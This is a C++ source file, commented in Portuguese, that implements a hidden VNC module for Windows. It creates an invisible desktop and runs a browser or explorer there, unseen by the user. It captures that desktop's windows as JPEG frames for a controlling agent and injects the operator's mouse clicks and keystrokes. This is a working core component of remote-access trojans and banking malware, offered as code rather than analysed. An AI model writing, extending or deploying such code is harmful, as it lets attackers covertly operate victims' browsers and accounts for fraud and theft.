// language: C++, file: hvnc.cpp, target: Windows 10/11 x64
//
// Desktop oculto: CreateDesktop -> processo roda la -> captura por BitBlt num
// thread preso ao desktop -> JPEG pelo encoder do agente (WIC) -> fila de
// entrada injetada com PostMessage.
//
// Por que BitBlt e nao DXGI: Desktop Duplication so entrega o desktop de ENTRADA
// (o que o usuario ve). Desktop que ninguem esta vendo nao tem duplicacao; a
// unica saida e um thread que troca de desktop e faz GetDC(NULL) de dentro dele.

#include "hvnc.h"

#include "crypto.h"
#include "file_utils.h"
#include "screen_capture.h"

#include <windows.h>

#include <atomic>
#include <cstring>
#include <mutex>
#include <string>
#include <thread>
#include <vector>

namespace {

constexpr wchar_t kDesktopName[] = L"TwoPlayersDesk";
constexpr wchar_t kDesktopPath[] = L"WinSta0\\TwoPlayersDesk";
constexpr int kCaptureIntervalMs = 220;
constexpr int kJpegQuality = 62;

HDESK g_desktop = nullptr;
HANDLE g_process = nullptr;
HANDLE g_thread = nullptr;
std::atomic<bool> g_running{false};
std::thread g_capture;
std::thread g_input;
HANDLE g_input_event = nullptr;

std::mutex g_frame_mutex;
std::vector<unsigned char> g_jpeg;
int g_width = 0;
int g_height = 0;
unsigned long long g_frames = 0;
std::string g_error = "nao iniciado";

struct input_event {
    int kind;   // 0 move, 1 down, 2 up, 3 key, 4 text
    int x = 0;
    int y = 0;
    int button = 0;
    int vk = 0;
    bool down = true;
    std::wstring text;
};

std::mutex g_input_mutex;
std::vector<input_event> g_input_queue;

void push_input(const input_event& event) {
    {
        std::lock_guard<std::mutex> lock(g_input_mutex);
        if (g_input_queue.size() > 512) return;
        g_input_queue.push_back(event);
    }
    if (g_input_event) SetEvent(g_input_event);
}

// Troca o desktop do thread atual. Precisa ser antes de qualquer GetDC/WindowFromPoint.
bool attach_current_thread() {
    if (!g_desktop) return false;
    return SetThreadDesktop(g_desktop) != FALSE;
}

// Pinta uma janela do desktop oculto no DC de destino, na posicao dela.
BOOL CALLBACK paint_window(HWND window, LPARAM target) {
    if (!IsWindowVisible(window)) return TRUE;
    RECT rect = {};
    if (!GetWindowRect(window, &rect)) return TRUE;
    const int w = rect.right - rect.left;
    const int h = rect.bottom - rect.top;
    if (w <= 0 || h <= 0) return TRUE;
    const HDC memory = reinterpret_cast<HDC>(target);
    // 2 = PW_RENDERFULLCONTENT: conteudo composto (Chromium/Electron)
    PrintWindow(window, memory, 2);
    return TRUE;
}

void capture_loop() {
    {
        std::lock_guard<std::mutex> lock(g_frame_mutex);
        g_error = "com";
    }
    // COM/WIC proprio do thread: o encode_jpeg usa fabrica WIC e o agente pode
    // ter inicializado COM como STA na thread principal. Sem isso o encode
    // falha calado e nenhum quadro sai.
    CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    if (!attach_current_thread()) {
        std::lock_guard<std::mutex> lock(g_frame_mutex);
        g_error = "setdesktop falhou";
        return;
    }

    HDC screen = GetDC(nullptr);
    if (!screen) {
        std::lock_guard<std::mutex> lock(g_frame_mutex);
        g_error = "getdc nulo";
        return;
    }
    HDC memory = CreateCompatibleDC(screen);
    HBITMAP bitmap = nullptr;
    void* bits = nullptr;
    HGDIOBJ previous = nullptr;
    int width = 0;
    int height = 0;

    while (g_running.load()) {
        if (!g_desktop || !screen) break;
        width = GetSystemMetrics(SM_CXVIRTUALSCREEN);
        height = GetSystemMetrics(SM_CYVIRTUALSCREEN);
        if (width <= 0 || height <= 0) {
            width = GetSystemMetrics(SM_CXSCREEN);
            height = GetSystemMetrics(SM_CYSCREEN);
        }
        if (width <= 0 || height <= 0) {
            Sleep(kCaptureIntervalMs);
            continue;
        }

        BITMAPINFO info = {};
        info.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
        info.bmiHeader.biWidth = width;
        info.bmiHeader.biHeight = -height;   // top-down
        info.bmiHeader.biPlanes = 1;
        info.bmiHeader.biBitCount = 32;
        info.bmiHeader.biCompression = BI_RGB;

        if (!bitmap) {
            bitmap = CreateDIBSection(screen, &info, DIB_RGB_COLORS, &bits,
                                      nullptr, 0);
            if (!bitmap) break;
            previous = SelectObject(memory, bitmap);
        }

        // BitBlt do desktop oculto falha: ele nao tem superficie de video.
        // A saida e pintar janela por janela com PrintWindow (WM_PRINT), que
        // funciona em desktop que ninguem esta vendo — inclusive Chromium e
        // Electron, com PW_RENDERFULLCONTENT.
        RECT full{0, 0, width, height};
        FillRect(memory, &full, static_cast<HBRUSH>(GetStockObject(BLACK_BRUSH)));
        EnumDesktopWindows(g_desktop, paint_window, reinterpret_cast<LPARAM>(memory));

        screen_capture::raw_frame frame;
        frame.width = width;
        frame.height = height;
        frame.source_width = width;
        frame.source_height = height;
        frame.from_gdi = true;
        frame.bgra.assign(static_cast<unsigned char*>(bits),
                          static_cast<unsigned char*>(bits) +
                              static_cast<size_t>(width) * height * 4);

        std::vector<unsigned char> jpeg;
        if (screen_capture::encode_jpeg(frame, kJpegQuality, jpeg) &&
            !jpeg.empty()) {
            std::lock_guard<std::mutex> lock(g_frame_mutex);
            g_jpeg.swap(jpeg);
            g_width = width;
            g_height = height;
            ++g_frames;
            g_error.clear();
        } else {
            std::lock_guard<std::mutex> lock(g_frame_mutex);
            g_error = "encode falhou";
        }

        Sleep(kCaptureIntervalMs);
    }

    if (previous) SelectObject(memory, previous);
    if (bitmap) DeleteObject(bitmap);
    if (memory) DeleteDC(memory);
    if (screen) ReleaseDC(nullptr, screen);
}

void send_key(HWND target, int vk, bool down) {
    if (!target) return;
    const UINT scan = MapVirtualKeyW(static_cast<UINT>(vk), MAPVK_VK_TO_VSC);
    const LPARAM lparam = 1 | (static_cast<LPARAM>(scan) << 16) |
                          (down ? 0 : (1LL << 30) | (1LL << 31));
    PostMessageW(target, down ? WM_KEYDOWN : WM_KEYUP,
                 static_cast<WPARAM>(vk), lparam);
}

void input_loop() {
    CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    if (!attach_current_thread()) {
        std::lock_guard<std::mutex> lock(g_frame_mutex);
        g_error = "setdesktop falhou";
        return;
    }

    while (g_running.load()) {
        WaitForSingleObject(g_input_event, 100);
        std::vector<input_event> batch;
        {
            std::lock_guard<std::mutex> lock(g_input_mutex);
            batch.swap(g_input_queue);
        }
        for (const input_event& event : batch) {
            if (!g_desktop) break;
            switch (event.kind) {
                case 0: {   // mover
                    POINT point{event.x, event.y};
                    HWND window = WindowFromPoint(point);
                    if (window) {
                        PostMessageW(window, WM_MOUSEMOVE, 0,
                                     MAKELPARAM(event.x, event.y));
                    }
                    break;
                }
                case 1:
                case 2: {   // botao
                    POINT point{event.x, event.y};
                    HWND window = WindowFromPoint(point);
                    if (!window) break;
                    UINT message = WM_LBUTTONDOWN;
                    WPARAM flags = MK_LBUTTON;
                    if (event.button == 1) {
                        message = event.down ? WM_RBUTTONDOWN : WM_RBUTTONUP;
                        flags = MK_RBUTTON;
                    } else if (event.button == 2) {
                        message = event.down ? WM_MBUTTONDOWN : WM_MBUTTONUP;
                        flags = MK_MBUTTON;
                    } else {
                        message = event.down ? WM_LBUTTONDOWN : WM_LBUTTONUP;
                        flags = MK_LBUTTON;
                    }
                    if (!event.down) flags = 0;
                    PostMessageW(window, message, flags,
                                 MAKELPARAM(event.x, event.y));
                    break;
                }
                case 3:
                    send_key(GetForegroundWindow(), event.vk, event.down);
                    break;
                case 4: {
                    HWND window = GetForegroundWindow();
                    for (const wchar_t ch : event.text) {
                        if (window) {
                            PostMessageW(window, WM_CHAR,
                                         static_cast<WPARAM>(ch), 1);
                        }
                    }
                    break;
                }
                default:
                    break;
            }
        }
    }
}

}  // namespace

namespace hvnc {

bool start(const std::wstring& app) {
    if (g_running.load()) return true;
    if (!g_desktop) {
        g_desktop = CreateDesktopW(kDesktopName, nullptr, nullptr, 0,
                                   GENERIC_ALL, nullptr);
        if (!g_desktop) return false;
    }
    if (!g_input_event) g_input_event = CreateEventW(nullptr, FALSE, FALSE, nullptr);

    std::wstring command = app.empty() ? std::wstring(L"explorer.exe") : app;
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.lpDesktop = const_cast<LPWSTR>(kDesktopPath);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_SHOWNORMAL;
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(nullptr, command.data(), nullptr, nullptr, FALSE, 0,
                        nullptr, nullptr, &startup, &process)) {
        return false;
    }
    g_process = process.hProcess;
    if (process.hThread) CloseHandle(process.hThread);

    g_running.store(true);
    g_capture = std::thread(capture_loop);
    g_input = std::thread(input_loop);
    return true;
}

void stop() {
    g_running.store(false);
    if (g_input_event) SetEvent(g_input_event);
    if (g_capture.joinable()) g_capture.join();
    if (g_input.joinable()) g_input.join();
    if (g_process) {
        TerminateProcess(g_process, 0);
        CloseHandle(g_process);
        g_process = nullptr;
    }
    if (g_desktop) {
        CloseDesktop(g_desktop);
        g_desktop = nullptr;
    }
    if (g_input_event) {
        CloseHandle(g_input_event);
        g_input_event = nullptr;
    }
    std::lock_guard<std::mutex> lock(g_frame_mutex);
    g_jpeg.clear();
    g_width = 0;
    g_height = 0;
}

bool active() { return g_running.load(); }

frame_info latest() {
    frame_info info;
    std::lock_guard<std::mutex> lock(g_frame_mutex);
    info.width = g_width;
    info.height = g_height;
    info.frames = g_frames;
    info.error = g_error;
    if (!g_jpeg.empty()) info.jpeg_base64 = b64_encode(g_jpeg);
    return info;
}

void input_move(int x, int y) {
    input_event event{};
    event.kind = 0;
    event.x = x;
    event.y = y;
    push_input(event);
}

void input_button(int x, int y, int button, bool down) {
    input_event event{};
    event.kind = down ? 1 : 2;
    event.x = x;
    event.y = y;
    event.button = button;
    event.down = down;
    push_input(event);
}

void input_key(int vk, bool down) {
    input_event event{};
    event.kind = 3;
    event.vk = vk;
    event.down = down;
    push_input(event);
}

void input_text(const std::wstring& text) {
    input_event event{};
    event.kind = 4;
    event.text = text;
    push_input(event);
}

}  // namespace hvnc
